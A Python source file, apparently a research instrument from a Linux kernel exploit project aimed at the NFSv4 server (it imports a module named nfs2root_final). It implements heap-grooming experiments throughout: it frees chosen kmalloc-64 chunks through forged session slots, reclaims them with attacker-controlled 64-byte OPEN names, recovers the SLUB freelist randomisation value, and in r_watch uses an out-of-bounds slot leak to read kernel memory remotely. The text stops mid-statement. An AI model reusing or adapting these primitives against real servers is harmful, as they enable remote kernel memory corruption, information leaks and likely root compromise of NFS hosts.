#!/usr/bin/env python3
"""recl_slab.py -- empirical study of the "free 3 known kmalloc-64 chunks and
reclaim them with 3 chosen 64-byte contents" step.

Lab instrument only (root + /proc/kcore ground truth).  Reuses the proven NFS
glue and the kfree-a-chosen-address primitive of reclaim_agent.Exp:

  * target chunks are LIVE 14-gid group_infos of a donor session (one per
    primed slot cred), so a whole kmalloc-64 page can be made 64/64 full;
  * kfree(addr) = forge a vehicle slot (cr_group_info=0, cr_principal=addr)
    and DESTROY the vehicle; free_session_slots() frees ascending slot index,
    so the destination slot with the LOWEST index must carry the HIGHEST
    address -> the three targets are freed in DESCENDING address order;
  * the pop order is proven after the fact by page->freelist + the encoded
    freepointer chain (stored = next ^ s->random ^ swab(obj+0x20));
  * reclaim = OPEN owner names (64-byte kmemdup), one per request, with
    AUTH_UNIX uid 0 and ZERO gids so nothing else in the request touches
    kmalloc-64.

usage: sudo python3 experiments/recl_slab.py 10.0.3.50 2049 \
           --recipe base|a|b|c|d|e|conn1 [--trial N]
"""
import argparse
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.dirname(HERE))
import nfs2root_final as F                              # noqa: E402
import reclaim_agent as RA                              # noqa: E402
from reclaim_agent import (KCore, Slab, Log, CHUNK, SLOT, kl, k32,    # noqa: E402
                           canon, kcname)

NG = 14                     # gids per AUTH_UNIX request (mountd w/o --manage-gids)
FP_OFF = 0x20               # kmalloc-64 freepointer offset


# --------------------------------------------------------------------- helpers
def swab(x):
    return int.from_bytes((x & 0xFFFFFFFFFFFFFFFF).to_bytes(8, "little"), "big")


def gi_in(buf, off, ng=NG):
    """group_info(14) shape test on an in-memory page image."""
    try:
        usage, n = struct.unpack_from("<iI", buf, off)
    except struct.error:
        return None
    if n != ng or not (1 <= usage <= 0xFFFF):
        return None
    gids = struct.unpack_from("<%dI" % ng, buf, off + 8)
    g0 = gids[0]
    if g0 < 100 or (g0 - 100) % ng:
        return None
    for k in range(ng):
        if gids[k] != g0 + k:
            return None
    return usage, (g0 - 100) // ng


class Study(RA.Exp):
    # ------------------------------------------------------------- kernel bits
    def cache_cpu(self, cache="kmalloc-64"):
        """struct kmem_cache + struct kmem_cache_cpu of CPU0 (5.10 layout,
        verified by dumping the object: size@0x18, object_size@0x1c,
        offset@0x28, cpu_partial@0x2c, min_partial@0x10; cpu_slab@0)."""
        c = self.slab.cache(cache)
        hdr = self.kread(c, 0x60)
        pcpu_off = kl(hdr, 0)
        size, osz = struct.unpack_from("<II", hdr, 0x18)
        off_field, cpu_partial = struct.unpack_from("<II", hdr, 0x28)
        min_partial = kl(hdr, 0x10)
        pcpu0 = kl(self.kread(self.slab.sym["__per_cpu_offset"], 8), 0)
        cc = pcpu0 + pcpu_off
        fl, tid, page, partial = struct.unpack_from("<QQQQ",
                                                    self.kread(cc, 0x20), 0)
        pva, qva = self.page2va(page), self.page2va(partial)
        return dict(cache="%#x" % c, cpu_off="%#x" % pcpu_off, cc="%#x" % cc,
                    size=size, object_size=osz, fp_offset=off_field,
                    cpu_partial=cpu_partial, min_partial=min_partial,
                    freelist="%#x" % fl if canon(fl) else fl, tid=tid,
                    page="%#x" % pva if pva else 0,
                    partial="%#x" % qva if qva else 0,
                    page_ptr="%#x" % page, partial_ptr="%#x" % partial)

    def pstate(self, va):
        pfn = (va - self.slab.pageoff) >> 12
        hdr = self.kread(self.slab.vmemmap + pfn * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        nxt, fl = kl(hdr, 8), kl(hdr, 0x20)
        nva, fva = self.page2va(nxt), None
        return dict(addr="%#x" % va, pfn=pfn, flags="%#x" % kl(hdr, 0),
                    next="%#x" % nva if nva else 0,
                    pobjects=struct.unpack_from("<i", hdr, 0x14)[0],
                    pages=struct.unpack_from("<i", hdr, 0x10)[0],
                    cache="%#x" % kl(hdr, 0x18),
                    freelist="%#x" % fl if canon(fl) else 0,
                    inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF,
                    frozen=(u >> 31) & 1)

    def page2va(self, ptr):
        lo = self.slab.vmemmap
        if not (lo <= ptr < lo + (0x4000000 * 64)):
            return None
        pfn = (ptr - lo) // 64
        return self.slab.pageoff + pfn * 0x1000

    def fl_len(self, head, limit=300):
        """Number of objects in a (c->freelist or page->freelist) chain."""
        if not self.s_random:
            return None
        cur, n = head, 0
        while canon(cur) and n < limit:
            n += 1
            try:
                stored = kl(self.kread(cur + FP_OFF, 8), 0)
            except ValueError:
                break
            cur = stored ^ self.s_random ^ swab(cur + FP_OFF)
        return n

    def rand_from(self, a, b):
        """s->random from one known free link a -> b."""
        try:
            stored = kl(self.kread(a + FP_OFF, 8), 0)
        except ValueError:
            return None
        r = stored ^ b ^ swab(a + FP_OFF)
        if r and r != (1 << 64) - 1:
            self.s_random = r
            self.log("DER| %#x -> %#x stored=%#x => s->random=%#x"
                     % (a, b, stored, r))
        return r

    def part_chain(self, head_va):
        out, cur, seen = [], self.u(head_va), set()
        while cur and cur not in seen and len(out) < 512:
            seen.add(cur)
            st = self.pstate(cur)
            out.append(st["addr"])
            nxt = self.u(st["next"])
            if not nxt:
                break
            cur = nxt
        return out

    def page_freelist_chain(self, va, limit=80):
        """Walk a page's SLUB freelist with the measured s->random."""
        if not self.s_random:
            return []
        st = self.pstate(va)
        cur = self.u(st["freelist"])
        out = []
        while canon(cur) and len(out) < limit:
            out.append("%#x" % cur)
            try:
                stored = kl(self.kread(cur + FP_OFF, 8), 0)
            except ValueError:
                break
            nxt = stored ^ self.s_random ^ swab(cur + FP_OFF)
            if not canon(nxt):
                break
            cur = nxt
        return out

    # ------------------------------------------------------------------ setup
    def wait_open(self):
        """Retry the sanity OPEN on the SAME client until nfsd accepts it.

        A brand new client cannot be created during the NFSv4 grace (a second
        EXCHANGE_ID/CREATE_SESSION is answered with 10063), so the client
        built by stage0() is kept and only the OPEN is retried; the session
        seqid is re-read from the carrier slot after every failure.
        """
        ses, slots = self.find_session(self.carrier, 4)
        sq = self.slot(slots[0])["seqid"] + 1
        for i in range(120):
            st = self.open_call(self.nf, self.carrier, sq,
                                (b"wait%03d-" % i + b"w" * 55)[:64])
            up = float(open("/proc/uptime").read().split()[0])
            self.log("WAIT| uptime=%.0f OPEN st=%s (seqid %d)" % (up, st, sq))
            # keep Exp.car_seq in sync with the carrier slot so that later
            # compounds (DESTROY) do not replay a used seqid: nfsd answers
            # 10063=SEQ_MISORDERED / 10076=SEQ_FALSE_RETRY otherwise.
            self.car_seq = self.slot(slots[0])["seqid"]
            sq = self.car_seq + 1
            if st == 0:
                return
            time.sleep(5)
        raise RuntimeError("nfsd never accepted an OPEN")

    def setup(self):
        """one client per process: EXCHANGE_ID + carrier + spray xprt"""
        self.sessions = []
        self.s_random = None
        try:
            self.stage0()
        except (RuntimeError, OSError) as e:
            self.log("WAIT| server not ready yet: %s" % (e,))
            self.wait_open()
        # spray socket, created + warmed BEFORE any free
        self.s3 = self.new_sock()
        self.nullproc(self.s3)
        self.new_spray()

    def new_spray(self):
        sid, maxr = self.create_session(self.s3, 4)
        self.s3sid = sid
        self.s3seq = 1
        self.log("READY| spray session %s on the pre-warmed spray xprt "
                 "(4 slots, seqid 1)" % sid.hex())

    def open1(self, name):
        st = self.open_call(self.s3, self.s3sid, self.s3seq, name)
        if st == 0:
            self.s3seq += 1
        return st

    # ------------------------------------------------------------------ donor
    def donor_page(self, nsess=3, slots=84, tag="DON"):
        """Prime nsess sessions with 14-gid AUTH_UNIX creds; pick the fullest
        kmalloc-64 page of live group_infos."""
        for k in range(nsess):
            sid, maxr = self.create_session(self.nf, slots)
            n = min(slots, maxr)
            bad = self.prime(self.nf, sid, n, 1000 + 1000 * k, NG,
                             100 + NG * slots * k)
            self.sessions.append(sid)
            self.log("%s| donor session %s slots=%d primed=%d fail=%d"
                     % (tag, sid.hex(), n, n, bad))
        self.slab.forget()
        cands = []
        for pfn, va in self.slab.pages("kmalloc-64"):
            try:
                img = self.kread(va, 4096)
            except ValueError:
                continue
            live = [c for c in range(64) if gi_in(img, c * CHUNK)]
            if len(live) >= 8:
                cands.append((len(live), va, live))
        cands.sort(reverse=True)
        for n, va, live in cands[:6]:
            self.log("%s| candidate page %#x: %d/64 live 14-gid group_infos"
                     % (tag, va, n))
        if not cands:
            raise RuntimeError("no kmalloc-64 page of live group_infos")
        n, va, live = cands[0]
        if n < 64:
            self.log("%s| [!] best page is NOT full (%d/64)" % (tag, n))
        return dict(page=va, live=live, live_n=n)

    def pick_targets(self, donor, k=3):
        """k chunks of the donor page, consecutive ascending addresses."""
        live = donor["live"]
        runs, cur = [], []
        for c in range(65):
            if c in set(live):
                cur.append(c)
            else:
                if len(cur) >= k:
                    runs.append(cur)
                cur = []
        if not runs:
            raise RuntimeError("no run of %d live chunks" % k)
        runs.sort(key=len, reverse=True)
        run = runs[0]
        off = (len(run) - k) // 2
        cells = run[off:off + k]
        return [donor["page"] + c * CHUNK for c in cells]

    @staticmethod
    def u(v):
        return int(v, 16) if isinstance(v, str) else v

    # ----------------------------------------------------------------- vehicle
    def vehicle(self, principals, slots=84, tag="VEH", uid=3000):
        keep = self.a.slots
        self.a.slots = slots
        try:
            veh = self.build_vehicle(tag, uid)
        finally:
            self.a.slots = keep
        plan = self.forge_principals(veh, principals, tag)
        if not all(w["ok"] for w in plan):
            raise RuntimeError("%s: forge failed" % tag)
        touched = set(w["dst_idx"] for w in plan) | set(w["src_idx"] for w in plan)
        if not self.safe_check(veh, tag, touched):
            raise RuntimeError("%s: unsafe to destroy" % tag)
        return veh

    def free_addrs(self, addrs, tag="FREE", slots=84, uid=3000):
        """kfree(addrs) via one DESTROY; addrs are freed in DESCENDING order."""
        free_order = sorted(addrs, reverse=True)
        veh = self.vehicle(free_order, slots=slots, tag=tag, uid=uid)
        pre = {a: self.kread(a, CHUNK) for a in addrs}
        st = self.destroy(veh["sid"])
        time.sleep(0.05)
        post = {a: self.kread(a, CHUNK) for a in addrs}
        freed = []
        for a in addrs:
            ch = [i for i in range(CHUNK) if pre[a][i] != post[a][i]]
            ok = any(FP_OFF <= i < FP_OFF + 8 for i in ch)
            freed.append(ok)
            self.log("%s| kfree(%#x) st=%s changed=%s -> %s"
                     % (tag, a, st, ch if len(ch) <= 10 else
                        "%d..%d" % (ch[0], ch[-1]), "FREED" if ok else "?!"))
        if not all(freed):
            raise RuntimeError("%s: not all targets were freed" % tag)
        if not self.s_random and len(free_order) >= 2:
            # consecutive kfree()s: the later object's freepointer encodes the
            # earlier one, so one known link yields s->random
            self.rand_from(free_order[-1], free_order[-2])
        return dict(veh=veh, st=st, order=free_order, pre=pre, post=post)

    # ------------------------------------------------------------------- spray
    def names(self, n, tag=b"SL"):
        out = []
        for i in range(n):
            nm = (b"%s%04d-" % (tag, i) + bytes([0x41 + (i % 26)]) * 64)[:64]
            out.append(nm)
        return out

    def spray(self, names, targets, ncap=None, pipe=None, tag="SPR"):
        """Allocate 64-byte OPEN names one at a time; after each, look at the
        kfree'd targets (content match) and at the target page's counters."""
        L = self.log
        page = targets[0] & ~0xFFF
        cc0 = self.cache_cpu()
        nfree = self.fl_len(self.u(cc0["freelist"])) if cc0["freelist"] else 0
        L("%s| at spray start: c->slab=%s holds %s free objects (c->freelist=%s)"
          % (tag, cc0["page"], nfree, cc0["freelist"]))
        got = {}                       # target -> open index
        seen = {}                      # open index -> which target
        rows = []
        ncap = ncap or len(names)
        if pipe:
            pipe(names)
            time.sleep(0.2)
        for i in range(min(ncap, len(names))):
            if not pipe:
                st = self.open1(names[i])
                if st != 0:
                    L("%s| OPEN#%d st=%s (stop)" % (tag, i, st))
                    break
            try:
                pst = self.pstate(page)
            except ValueError:
                pst = {}
            row = dict(i=i, inuse=pst.get("inuse"), frozen=pst.get("frozen"),
                       cfree=self.cache_cpu()["freelist"])
            for t in targets:
                raw = self.kread(t, CHUNK)
                if raw == names[i] and t not in got:
                    got[t] = i
                    seen[i] = t
                    row["hit"] = "%#x" % t
            row["cs"] = row.pop("cfree")
            rows.append(row)
            if len(got) == len(targets):
                # a few extra allocations to see the tail
                for j in range(i + 1, min(i + 4, len(names))):
                    if not pipe:
                        self.open1(names[j])
                break
        L("%s| target -> first OPEN index that put a name there: %s"
          % (tag, ", ".join("%#x->%s" % (t, got.get(t)) for t in sorted(targets))))
        L("%s| order of consumption: %s"
          % (tag, " ".join("%#x" % seen[i] for i in sorted(seen))))
        if got:
            L("%s| delay (min/max/spread) = %d/%d/%d ; consecutive=%s ; "
              "ascending==address order: %s"
              % (tag, min(got.values()), max(got.values()),
                 max(got.values()) - min(got.values()),
                 (max(got.values()) - min(got.values()) + 1) == len(got),
                 [seen[i] for i in sorted(seen)] == sorted(targets)))
        L("%s| delay vs free objects in the old c->slab: %s vs %s"
          % (tag, min(got.values()) if got else None, nfree))
        terse = [(r["i"], r["inuse"], r["frozen"], r["cs"], r.get("hit"))
                 for r in rows if r["i"] < 12 or r.get("hit")
                 or r["i"] % 16 == 0]
        L("%s| (i, page_inuse, frozen, c->freelist, hit): %s" % (tag, terse))
        return dict(got={("%#x" % t): v for t, v in got.items()},
                    order=["%#x" % seen[i] for i in sorted(seen)],
                    rows=rows[:160], names=len(names), cslab=cc0["page"],
                    cslab_free=nfree)

    # ---------------------------------------------------------------- recipes
    def r_base(self):
        """1. baseline: full donor page, free 3 (descending), spray names."""
        L = self.log
        don = self.donor_page(3, 84, "BASE")
        tgt = self.pick_targets(don, 3)
        L("BASE| page %#x (%d/64 live GIs), targets %s"
          % (don["page"], don["live_n"], " ".join("%#x" % t for t in tgt)))
        self.log_state("BASE-pre", don["page"], tgt)
        f = self.free_addrs(tgt, "BASEF")
        self.log_state("BASE-postfree", don["page"], tgt)
        self.derive_random(tgt, f)
        self.log_state("BASE-postfree2", don["page"], tgt)
        nm = self.names(self.a.opens, b"BS")
        r = self.spray(nm, tgt, tag="BASE")
        r["page"] = "%#x" % don["page"]
        r["live"] = don["live_n"]
        return r

    def r_a(self):
        """3a. free 2 priming chunks of the page, let the allocator activate
        the page as c->slab (63/64), then free 3 and allocate 4."""
        L = self.log
        don = self.donor_page(3, 84, "A")
        live = don["live"]
        # 5 targets: 3 consecutive + 2 priming chunks far from them
        tgt = self.pick_targets(don, 3)
        used = set((t - don["page"]) // CHUNK for t in tgt)
        primes = []
        for c in live:
            if c not in used and abs(c - used_idx(tgt, don)) > 3:
                primes.append(don["page"] + c * CHUNK)
            if len(primes) == 2:
                break
        L("A| page %#x targets %s priming %s"
          % (don["page"], " ".join("%#x" % t for t in tgt),
             " ".join("%#x" % p for p in primes)))
        self.log_state("A-pre", don["page"], tgt)
        self.free_addrs(primes, "APRIME")
        st = self.pstate(don["page"])
        L("A| after priming frees: inuse=%d frozen=%d freelist=%s"
          % (st["inuse"], st["frozen"], st["freelist"]))
        self.log_state("A-postprime", don["page"], tgt)
        # allocate junk conns one by one until c->slab becomes our page
        junk = self.new_sock()
        self.nullproc(junk)
        got = None
        for i in range(200):
            self.create_session(junk, 1)
            cc = self.cache_cpu()
            st = self.pstate(don["page"])
            if cc["page"] == "%#x" % don["page"]:
                got = i
                L("A| c->slab == our page after %d junk conns: inuse=%d "
                  "frozen=%d c->freelist=%s page->freelist=%s"
                  % (i, st["inuse"], st["frozen"], cc["freelist"],
                     st["freelist"]))
                break
        if got is None:
            L("A| [!] allocator never made our page c->slab in 200 conns")
        self.log_state("A-cslab", don["page"], tgt)
        f = self.free_addrs(tgt, "AF")
        self.derive_random(tgt, f)
        self.log_state("A-postfree", don["page"], tgt)
        nm = self.names(32, b"AS")
        r = self.spray(nm, tgt, ncap=4, tag="A4")
        L("A| then %d more names" % self.a.opens)
        nm2 = self.names(self.a.opens, b"A2")
        r2 = self.spray(nm2, tgt, tag="A64")
        r["page"] = "%#x" % don["page"]
        r["cslab_reached_after"] = got
        r["first4"] = r.get("got")
        r["second"] = dict(got=r2.get("got"), order=r2.get("order"),
                           cslab_free=r2.get("cslab_free"))
        if not r.get("got"):
            r["got"] = r2.get("got") or {}
            r["order"] = r2.get("order") or []
            r["cslab_free"] = r2.get("cslab_free")
        return r

    def r_b(self):
        """3b. full page, free 3, allocate 4, then 64 more."""
        L = self.log
        don = self.donor_page(3, 84, "B")
        tgt = self.pick_targets(don, 3)
        L("B| page %#x (%d/64) targets %s"
          % (don["page"], don["live_n"], " ".join("%#x" % t for t in tgt)))
        self.log_state("B-pre", don["page"], tgt)
        f = self.free_addrs(tgt, "BF")
        self.log_state("B-postfree", don["page"], tgt)
        self.derive_random(tgt, f)
        self.log_state("B-postfree2", don["page"], tgt)
        nm = self.names(32, b"BS")
        r = self.spray(nm, tgt, ncap=4, tag="B4")
        L("B| then %d more names" % self.a.opens)
        r2 = self.spray(self.names(self.a.opens, b"B2"), tgt, tag="B64")
        r["page"] = "%#x" % don["page"]
        r["first4"] = r.get("got")
        r["second"] = dict(got=r2.get("got"), order=r2.get("order"),
                           cslab_free=r2.get("cslab_free"))
        if not r.get("got"):
            r["got"] = r2.get("got") or {}
            r["order"] = r2.get("order") or []
            r["cslab_free"] = r2.get("cslab_free")
        return r

    def r_c(self):
        """3c. free 63 of a 64/64 page (empty slab) and watch it go away."""
        L = self.log
        don = self.donor_page(3, 84, "C")
        page = don["page"]
        tgt = self.pick_targets(don, 3)
        victims = [page + c * CHUNK for c in don["live"]][:64]
        L("C| page %#x full=%d ; freeing ALL %d chunks (the 3 sentinels %s "
          "are part of them)" % (page, don["live_n"], len(victims),
                                 " ".join("%#x" % t for t in tgt)))
        self.log_state("C-pre", page, tgt)
        # build BOTH vehicles before any free: a vehicle allocates one 64-byte
        # conn, which must not be able to land on the page we are emptying
        half = len(victims) // 2
        parts = (victims[:half], victims[half:])
        vehs = [self.vehicle(sorted(p, reverse=True), slots=84,
                             tag="CF%d" % j, uid=5000 + 100 * j)
                for j, p in enumerate(parts)]
        for j, part in enumerate(parts):
            st = self.destroy(vehs[j]["sid"])
            time.sleep(0.05)
            stt = self.pstate(page)
            L("C| after vehicle %d (DESTROY st=%s, %d chunks): inuse=%d "
              "objects=%d frozen=%d freelist=%s flags=%s"
              % (j, st, len(part), stt["inuse"], stt["objects"],
                 stt["frozen"], stt["freelist"], stt["flags"]))
            self.log_state("C-part%d" % j, page, tgt)
        st = self.pstate(page)
        discarded = not (int(st["flags"], 16) & (1 << 9))
        L("C| empty-slab verdict: inuse=%d freelist=%s slab_cache=%s "
          "PG_slab=%s -> %s"
          % (st["inuse"], st["freelist"], st["cache"],
             bool(int(st["flags"], 16) & (1 << 9)),
             "DISCARDED to buddy/pcp" if discarded else "still in the cache"))
        # try to see where the page went
        try:
            c = self.slab.cache("kmalloc-64")
            L("C| kmalloc-64 cache %#x ; the page's cache field is %#x"
              % (c, self.u(st["cache"])))
        except Exception:
            pass
        nm = self.names(self.a.opens, b"CS")
        r = self.spray(nm, tgt, tag="C64")
        r["page"] = "%#x" % page
        r["discarded"] = bool(discarded)
        r["pstate"] = st
        return r

    def r_d(self):
        """3d. spray 512+ 64-byte objects first, then free 3, then allocate."""
        L = self.log
        don = self.donor_page(3, 84, "D")
        tgt = self.pick_targets(don, 3)
        L("D| page %#x (%d/64) targets %s"
          % (don["page"], don["live_n"], " ".join("%#x" % t for t in tgt)))
        self.log_state("D-pre", don["page"], tgt)
        spray = self.new_sock()
        self.nullproc(spray)
        t0 = time.time()
        for i in range(512):
            self.create_session(spray, 1)
        L("D| 512 junk conns in %.2fs" % (time.time() - t0))
        self.log_state("D-sprayed", don["page"], tgt)
        f = self.free_addrs(tgt, "DF")
        self.log_state("D-postfree", don["page"], tgt)
        self.derive_random(tgt, f)
        nm = self.names(self.a.opens, b"DS")
        r = self.spray(nm, tgt, tag="D")
        r["page"] = "%#x" % don["page"]
        return r

    def r_e(self):
        """3e. DESTROY and the OPENs inside ONE compound:
        [SEQUENCE(s3), DESTROY(vehicle), PUTFH, OPEN x n].
        The compound runs in one nfsd thread, so the kfree()s of the vehicle
        (ascending slot index = descending address) happen immediately before
        the first OPEN allocates its owner name."""
        L = self.log
        don = self.donor_page(3, 84, "E")
        tgt = self.pick_targets(don, 3)
        L("E| page %#x (%d/64) targets %s"
          % (don["page"], don["live_n"], " ".join("%#x" % t for t in tgt)))
        self.log_state("E-pre", don["page"], tgt)
        free_order = sorted(tgt, reverse=True)
        veh = self.vehicle(free_order, slots=84, tag="EF", uid=3000)
        pre = {a: self.kread(a, CHUNK) for a in tgt}
        nm = self.names(16, b"ES")
        nopen = 6
        sq = self.s3seq
        ops = [F.sequence(self.s3sid, sq, 0, 0),
               F.p32(F.OP_DESTROY) + veh["sid"],
               F.p32(F.OP_PUTFH) + F.opaque(self.fh)]
        ops += [F.open_fh(self.clid, nm[i]) for i in range(nopen)]
        F.CRED[0] = (0, [], b"rc")
        try:
            self.s3seq = sq + 1
            r = self.s3.call(F.compound(b"", ops), F.AUTH_UNIX)
        finally:
            F.CRED[0] = None
        st, wops = F.walk(r)
        L("E| one compound SEQUENCE+DESTROY+%d OPEN: status=%s op statuses=%s"
          % (nopen, st, [s for _, s, _ in wops]))
        time.sleep(0.05)
        got = {}
        for t in tgt:
            raw = self.kread(t, CHUNK)
            try:
                got[t] = nm.index(raw)
            except ValueError:
                got[t] = None
        L("E| target -> OPEN index in the same compound: %s"
          % ", ".join("%#x->%s" % (t, got[t]) for t in sorted(tgt)))
        self.log_state("E-post", don["page"], tgt)
        return dict(got={("%#x" % t): v for t, v in got.items()},
                    order=["%#x" % t for t in sorted(tgt, key=lambda x: got[x]
                                                   if got[x] is not None else 99)],
                    status=st, op_status=[s for _, s, _ in wops],
                    page="%#x" % don["page"], mode="single-compound")

    def page_cache(self, va):
        pfn = (va - self.slab.pageoff) >> 12
        hdr = self.kread(self.slab.vmemmap + pfn * 64, 32)
        return dict(cache=kl(hdr, 0x18), pgs=bool(kl(hdr, 0) & (1 << 9)),
                    freelist=kl(hdr, 0x20), inuse=None)

    def r_watch(self):
        """Remote watcher: prove that a slot page whose NEXT physical page is a
        kmalloc-64 slab page lets the OOB slot leak read that page's chunk
        contents (freepointers included), byte-for-byte identical to kcore."""
        L = self.log
        don = self.donor_page(3, 84, "W")
        sid, maxr = self.create_session(self.nf, 84)
        nprime = min(84, maxr)
        bad = self.prime(self.nf, sid, nprime, 1000, NG, 100)
        self.slab.forget()
        ses, slots = self.find_session(sid, nprime)
        if not ses:
            raise RuntimeError("victim session not found")
        facts = self.slot_facts(slots)
        pages = sorted(set(f["addr"] & ~0xFFF for f in facts))
        L("W| victim %s @ %#x slots=%d in %d pages, prime_fail=%d"
          % (sid.hex(), ses, len(facts), len(pages), bad))
        c64 = self.slab.cache("kmalloc-64")
        by_addr = {f["addr"]: i for i, f in enumerate(facts)}
        adj = []
        for p in pages:
            nc = self.page_cache(p + 0x1000)
            same = nc["cache"] == c64 and nc["pgs"]
            L("W| slot page %#x -> next page %#x: slab_cache=%#x PG_slab=%s%s"
              % (p, p + 0x1000, nc["cache"], nc["pgs"],
                 "  <== KMALLOC-64" if same else ""))
            if same:
                adj.append(p)
        cands = []
        for p in pages:
            for j0, f in enumerate(facts):
                d = f["addr"] + SLOT
                if d not in by_addr:
                    continue
                w0 = d + 0x47
                if not (p <= w0 < p + 0x1000):
                    continue
                if (p + 0x1000) - w0 < 0x2C0:
                    continue
                cands.append((0 if (p in adj) else 1, j0, w0, p))
        cands.sort()
        L("W| %d/%d slot pages are followed by a kmalloc-64 page: %s"
          % (len(adj), len(pages), " ".join("%#x" % p for p in adj)))
        L("W| %d leak candidates (adjacent first): %s"
          % (len(cands), [(j, "%#x" % w) for _, j, w, _ in cands[:5]]))
        if not cands:
            return dict(adjacent=len(adj), cands=0,
                        note="no slot page is followed by a kmalloc-64 page")
        _r, j0, w0, p_slot = cands[0]
        p = p_slot + 0x1000
        f = facts[j0]
        d = f["addr"] + SLOT
        di = by_addr[d]
        dst = facts[di]
        gi = self.gi_facts(dst["gi"])
        if not gi:
            raise RuntimeError("destination slot has no live group_info")
        # --- free three live chunks of the adjacent kmalloc-64 page first
        live = self.kread(p, 4096)
        live_gi = [p + c * CHUNK for c in range(64) if gi_in(live, c * CHUNK)]
        tgt = [t for t in live_gi if t != dst["gi"]][:3]
        L("W| adjacent kmalloc-64 page %#x holds %d live group_infos; targets %s"
          % (p, len(live_gi), " ".join("%#x" % t for t in tgt)))
        if len(tgt) == 3:
            self.free_addrs(tgt, "WF")
        # --- the OOB store + replay
        st = self.seq_store(sid, j0, f["seqid"] + 1,
                            self.cred_tag(gi=dst["gi"], uid=0, gid=0, flavor=1,
                                          datalen=self.a.datalen))
        now = self.slot(d)
        L("W| store slot[%d]@%#x -> slot[%d]@%#x : gi=%#x datalen=%d st=%s"
          % (j0, f["addr"], di, d, now["gi"], now["datalen"], st))
        if now["datalen"] != self.a.datalen or now["gi"] != dst["gi"]:
            raise RuntimeError("leak store did not land")
        r = self.seq_replay(sid, di, now["seqid"], flavor=F.AUTH_UNIX,
                            cred=(0, list(gi[2]), b"rc"))
        blob = r[-self.a.datalen:] if r and len(r) >= self.a.datalen + 8 else None
        if not blob:
            raise RuntimeError("replay returned no leak window")
        L("W| got a %d-byte window anchored at %#x" % (len(blob), w0))
        out = dict(window="%#x" % w0, blob=len(blob), adjacent=len(adj),
                   adjacent_pages=["%#x" % x for x in adj])
        # --- compare with kcore
        detail = []
        for pg in pages + adj:
            off = pg - w0
            if off < 0 or off >= len(blob):
                continue
            n = min(0x1000, len(blob) - off)
            detail.append((("%#x" % pg), n, blob[off:off + n] == self.kread(pg, n)))
        L("W| window vs kcore (page, visible bytes, identical): %s" % detail)
        off = p - w0
        if 0 <= off < len(blob):
            n = min(0x1000, len(blob) - off)
            k2 = self.kread(p, n)
            eq = [blob[off + c * CHUNK:off + (c + 1) * CHUNK]
                  == k2[c * CHUNK:(c + 1) * CHUNK] for c in range(n // CHUNK)]
            out["kmalloc64_page"] = "%#x" % p
            out["prefix_bytes"] = n
            out["chunks_equal"] = "%d/%d" % (sum(eq), len(eq))
            out["first_chunks"] = eq[:12]
            L("W| remote view of the adjacent kmalloc-64 page %#x: %d visible "
              "bytes, %d/%d chunks byte-identical to kcore"
              % (p, n, sum(eq), len(eq)))
            if tgt:
                fp = []
                for t in tgt:
                    o = off + (t - p)
                    if o + FP_OFF + 8 <= len(blob):
                        fp.append((("%#x" % t),
                                   "%#x" % self.u(blob[o + FP_OFF:o + FP_OFF + 8]),
                                   "%#x" % self.u(k2[t - p + FP_OFF:
                                                     t - p + FP_OFF + 8])))
                out["freepointers_remote"] = fp
                L("W| freed chunk (addr, remote freepointer, kcore freepointer): %s"
                  % (fp,))
                out["see_freepointer"] = bool(fp) and all(a == b for _, a, b in fp)
        return out

    def r_conn1(self):
        """4. one forged target: is the vehicle's own conn the deepest?"""
        L = self.log
        don = self.donor_page(2, 84, "K1")
        tgt = self.pick_targets(don, 1)
        L("K1| donor page %#x target %#x" % (don["page"], tgt[0]))
        veh = self.vehicle(sorted(tgt, reverse=True), slots=84, tag="K1F",
                           uid=3000)
        # find the vehicle's own conn: the session object's se_conns list
        ses, slots = self.find_session(veh["sid"], 84)
        head = ses + RA.SE_CONNS
        nxt = kl(self.kread(head, 8), 0)
        # se_conns links &conn->cn_persession, the FIRST field of nfsd4_conn,
        # so the chunk address IS the list pointer (measured: the address also
        # appears in the free batch).
        conn = nxt if canon(nxt) else 0
        L("K1| vehicle session %#x ; se_conns.next=%#x -> conn %#x"
          % (ses, nxt, conn))
        self.log_state("K1-pre", don["page"], tgt)
        self.slab.forget()
        pre_all = self.page_images("kmalloc-64")
        pre = self.kread(tgt[0], CHUNK)
        st = self.destroy(veh["sid"])
        time.sleep(0.05)
        post = self.kread(tgt[0], CHUNK)
        ch = [i for i in range(CHUNK) if pre[i] != post[i]]
        L("K1| DESTROY st=%s target changed bytes %s" % (st, ch))
        after_all = self.page_images("kmalloc-64")
        diff = self.diff_pages(pre_all, after_all)
        L("K1| kmalloc-64 chunks freed by this one DESTROY: %d -> %s"
          % (len(diff), " ".join("%#x" % a for a in diff)))
        L("K1| target in batch: %s ; vehicle conn in batch: %s"
          % (tgt[0] in diff, conn in diff))
        # free order is fixed by the code path; if both chunks live in the
        # same page the freepointer chain proves it
        if (tgt[0] & ~0xFFF) == (conn & ~0xFFF) and not self.s_random:
            self.rand_from(tgt[0], conn)
        else:
            self.log("K1| target page %#x vs conn page %#x: %s"
                     % (tgt[0] & ~0xFFF, conn & ~0xFFF,
                        "SAME page (chain readable)"
                        if (tgt[0] & ~0xFFF) == (conn & ~0xFFF)
                        else "different pages (order only via allocation)"))
        stt = self.pstate(don["page"])
        L("K1| target page inuse=%d freelist=%s" % (stt["inuse"], stt["freelist"]))
        self.log_state("K1-postfree", don["page"], tgt)
        # allocation order
        nm = self.names(16, b"KS")
        got = []
        for i in range(8):
            s = self.open1(nm[i])
            c1 = self.kread(tgt[0], CHUNK) == nm[i]
            c2 = self.kread(conn, CHUNK) == nm[i] if canon(conn) else False
            got.append((i, s, "target" if c1 else ("conn" if c2 else "-")))
        L("K1| allocation order: %s" % got)
        return dict(target="%#x" % tgt[0], conn="%#x" % conn, order=got,
                    pstate=stt, page="%#x" % don["page"])

    # ------------------------------------------------------------ diagnostics
    def log_state(self, tag, page, tgt):
        L = self.log
        cc = self.cache_cpu()
        st = self.pstate(page)
        chain = self.part_chain(cc["partial"])
        pos = None
        for i, a in enumerate(chain):
            if a == "%#x" % page:
                pos = i
        L("%s| cpu: c->slab=%s(%s) c->freelist=%s tid=%#x | page: inuse=%d/%d "
          "frozen=%d freelist=%s next=%s | c->partial(%d)=%s pos=%s"
          % (tag, cc["page"], cc["page_ptr"], cc["freelist"], cc["tid"],
